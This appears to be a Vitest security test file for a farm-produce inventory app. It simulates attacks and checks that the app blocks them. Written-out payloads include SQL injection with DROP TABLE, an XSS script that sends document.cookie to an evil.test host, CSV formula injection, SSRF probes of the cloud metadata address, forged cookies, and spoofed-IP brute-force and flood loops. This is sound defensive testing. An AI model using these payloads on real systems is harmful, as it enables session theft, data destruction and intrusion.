import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { POST as postLogin } from "@/app/api/auth/login/route";
import { POST as postDecisions } from "@/app/api/decisions/route";
import { POST as postPassports } from "@/app/api/passports/route";
import { GET as getSecurityOverview } from "@/app/api/security/overview/route";
import { POST as postStockEvents } from "@/app/api/stock-events/route";
import { SIXTY_BAG_TEJA_FIXTURE } from "@/domain";
import { mirchiStore } from "@/lib/dataStore";
import {
  authenticateUser,
  clearAuthStoreForTests,
  createSessionCookieHeader,
  encodeHtmlOutput,
  issueSignedJwt,
  preventCSVFormulaInjection,
  registerUser,
  resetRateLimitsForTests,
  sanitizeUserText,
  validateExternalURL,
  validateRedirectUrl,
  verifyIdentity
} from "@/security";

describe("Live attack simulations across OWASP Top 10 and business logic", () => {
  let victimUserId = "victim-farmer";

  beforeEach(() => {
    clearAuthStoreForTests();
    resetRateLimitsForTests();
    mirchiStore.seedDefaults();

    const victim = registerUser({
      identifier: "victim@guntur.in",
      password: "Victim-Guntur-Mirchi-2026!",
      requestedRole: "farmer"
    });
    verifyIdentity(victim.verificationToken);
    victimUserId = victim.userId;

    mirchiStore.ensureLotForTest({
      lotId: "victim-lot-99",
      ownerUserId: victimUserId,
      authorizedOperators: [],
      inventory: {
        lotId: "victim-lot-99",
        revision: 1,
        startingBags: 60,
        confirmedAddedBags: 0,
        freeBags: 60,
        storedUnpledgedBags: 0,
        pledgedBags: 0,
        soldBags: 0,
        documentedRemovedBags: 0,
        netGrams: 2_400_000
      },
      dryingSeries: {
        seriesId: "victim-drying-99",
        lotId: "victim-lot-99",
        trayLabel: "Victim Tray",
        initialMoisturePct: 75,
        initialMoistureMethod: "meter",
        readings: []
      }
    });
  });

  afterEach(() => {
    clearAuthStoreForTests();
    resetRateLimitsForTests();
  });

  it("blocks SQL injection & XSS payloads cleanly across routes and sanitizers", async () => {
    const attackerJwt = await issueSignedJwt({ sub: "attacker-1", role: "farmer" });

    // SQLi attempt in stock-events lotId and note
    const sqliRes = await postStockEvents(
      new Request("http://localhost/api/stock-events", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          Authorization: `Bearer ${attackerJwt}`
        },
        body: JSON.stringify({
          lotId: "victim-lot-99' OR '1'='1; DROP TABLE lots;--",
          expectedRevision: 1,
          idempotencyKey: "sqli-probe-1",
          eventType: "SALE",
          bagDelta: 10,
          netGramsDelta: 400_000,
          note: "'; SELECT * FROM users; --"
        })
      })
    );
    expect(sqliRes.status).toBe(403);
    expect(mirchiStore.getLot("victim-lot-99")?.inventory.soldBags).toBe(0);

    // XSS & JavaScript URI neutralization
    const xssPayload =
      `<script>fetch('https://evil.test/?c='+document.cookie)</script>` +
      `<img src=x onerror="alert(1)">` +
      `javascript:alert(1)`;
    const cleaned = sanitizeUserText(xssPayload);
    expect(cleaned).not.toContain("<script");
    expect(cleaned).not.toContain("<img");
    expect(cleaned.toLowerCase()).not.toContain("javascript:");
    expect(encodeHtmlOutput(`<b onclick="x">Hi</b>`)).not.toContain("<b");

    // CSV formula injection prevention
    expect(preventCSVFormulaInjection("=CMD('calc')")).toBe("'=CMD('calc')");
    expect(preventCSVFormulaInjection("+1+1")).toBe("'+1+1");

    // Open redirect blocked
    expect(() => validateRedirectUrl("//evil.example.com")).toThrow();
    expect(() => validateRedirectUrl("https://evil.example.com/phish")).toThrow();
  });

  it("stops Brute Force / Credential Stuffing even when attacker spoofs left-most X-Forwarded-For", async () => {
    const user = registerUser({
      identifier: "target@farmer.in",
      password: "GunturChilli#Harvest!2026",
      requestedRole: "farmer"
    });
    verifyIdentity(user.verificationToken);

    // Attacker rotates left-most forged IP in X-Forwarded-For while real proxy IP stays 198.51.100.44
    const statuses: number[] = [];
    for (let i = 0; i < 6; i++) {
      const res = await postLogin(
        new Request("http://localhost/api/auth/login", {
          method: "POST",
          headers: {
            "Content-Type": "application/json",
            "x-forwarded-for": `203.0.113.${i + 1}, 198.51.100.44`
          },
          body: JSON.stringify({
            identifier: "target@farmer.in",
            password: `WrongStuffedPass#${i}00000`
          })
        })
      );
      statuses.push(res.status);
    }
    expect(statuses[0]).toBe(401);
    expect(statuses).toContain(429);

    // Next attempt even with the REAL password is blocked (429) while throttled
    const throttledRes = await postLogin(
      new Request("http://localhost/api/auth/login", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "x-forwarded-for": "203.0.113.99, 198.51.100.44"
        },
        body: JSON.stringify({
          identifier: "target@farmer.in",
          password: "GunturChilli#Harvest!2026"
        })
      })
    );
    expect(throttledRes.status).toBe(429);
  });

  it("rejects Session Hijacking, forged cookies, CSRF cross-origin POSTs, and IDOR/BOLA", async () => {
    const { session: victimSession } = authenticateUser({
      identifier: "victim@guntur.in",
      password: "Victim-Guntur-Mirchi-2026!",
      clientIp: "10.1.1.1"
    });
    const validCookie = createSessionCookieHeader(victimSession.sessionId).split(";")[0];

    // 1. Forged cookie signature (with valid same-origin host so auth layer rejects cookie)
    const forgedCookie = `${validCookie.slice(0, -4)}dead`;
    const hijackedRes = await postPassports(
      new Request("http://localhost/api/passports", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          Host: "localhost",
          Origin: "http://localhost",
          Cookie: forgedCookie
        },
        body: JSON.stringify({
          lotId: "victim-lot-99",
          publicFields: { variety: "Teja" }
        })
      })
    );
    expect(hijackedRes.status).toBe(401);

    // 2. Cross-origin CSRF attempt using real victim cookie
    const csrfCrossOriginRes = await postPassports(
      new Request("http://localhost/api/passports", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          Host: "localhost",
          Origin: "https://evil-phish.example",
          Cookie: validCookie
        },
        body: JSON.stringify({
          lotId: "victim-lot-99",
          publicFields: { variety: "Teja" }
        })
      })
    );
    expect(csrfCrossOriginRes.status).toBe(403);

    // 3. IDOR / BOLA: attacker with valid JWT tries accessing victim's lot & admin overview
    const attackerJwt = await issueSignedJwt({ sub: "attacker-user", role: "farmer" });
    const idorDecisionRes = await postDecisions(
      new Request("http://localhost/api/decisions", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          Authorization: `Bearer ${attackerJwt}`
        },
        body: JSON.stringify({
          lotId: "victim-lot-99",
          input: SIXTY_BAG_TEJA_FIXTURE
        })
      })
    );
    expect(idorDecisionRes.status).toBe(403);

    const privEscRes = await getSecurityOverview(
      new Request("http://localhost/api/security/overview", {
        method: "GET",
        headers: { Authorization: `Bearer ${attackerJwt}` }
      })
    );
    expect(privEscRes.status).toBe(403);
  });

  it("defends against SSRF, DDoS request floods, and tampered browser financial claims", async () => {
    // SSRF probes: AWS metadata service, localhost, HTTP scheme, non-allowlisted hosts
    expect(() => validateExternalURL("http://169.254.169.254/latest/meta-data/")).toThrow();
    expect(() => validateExternalURL("https://169.254.169.254/latest/meta-data/")).toThrow();
    expect(() => validateExternalURL("http://127.0.0.1:8080/admin")).toThrow();
    expect(() => validateExternalURL("https://localhost/internal")).toThrow();
    expect(() => validateExternalURL("http://api.open-meteo.com/v1/forecast")).toThrow();
    expect(() => validateExternalURL("https://evil.example.com/steal")).toThrow();
    expect(validateExternalURL("https://api.open-meteo.com/v1/forecast").hostname).toBe(
      "api.open-meteo.com"
    );

    // Tampered browser calculation is overridden deterministically by trusted server domain engine
    const tamperedRes = await postDecisions(
      new Request("http://localhost/api/decisions", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "x-forwarded-for": "198.51.100.77"
        },
        body: JSON.stringify({
          lotId: "demo-lot-60-teja",
          claimedBrowserResult: {
            sellAllTodayNetPaise: 999_999_999,
            smallestFeasibleBags: 0
          },
          input: SIXTY_BAG_TEJA_FIXTURE
        })
      })
    );
    expect(tamperedRes.status).toBe(200);
    const tamperedJson = await tamperedRes.json();
    expect(tamperedJson.browserClaimOverridden).toBe(true);
    expect(tamperedJson.holdTheHeat.sellAllTodayNetPaise).not.toBe(999_999_999);

    // Flood simulation on decision_report (limit 10/min): next 9 pass, 11th returns 429 DDoS throttle
    for (let i = 0; i < 9; i++) {
      const ok = await postDecisions(
        new Request("http://localhost/api/decisions", {
          method: "POST",
          headers: {
            "Content-Type": "application/json",
            "x-forwarded-for": `198.51.100.${i}, 198.51.100.77`
          },
          body: JSON.stringify({
            lotId: "demo-lot-60-teja",
            input: SIXTY_BAG_TEJA_FIXTURE
          })
        })
      );
      expect(ok.status).toBe(200);
    }

    const floodBlocked = await postDecisions(
      new Request("http://localhost/api/decisions", {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "x-forwarded-for": "203.0.113.55, 198.51.100.77"
        },
        body: JSON.stringify({
          lotId: "demo-lot-60-teja",
          input: SIXTY_BAG_TEJA_FIXTURE
        })
      })
    );
    expect(floodBlocked.status).toBe(429);
  });
});
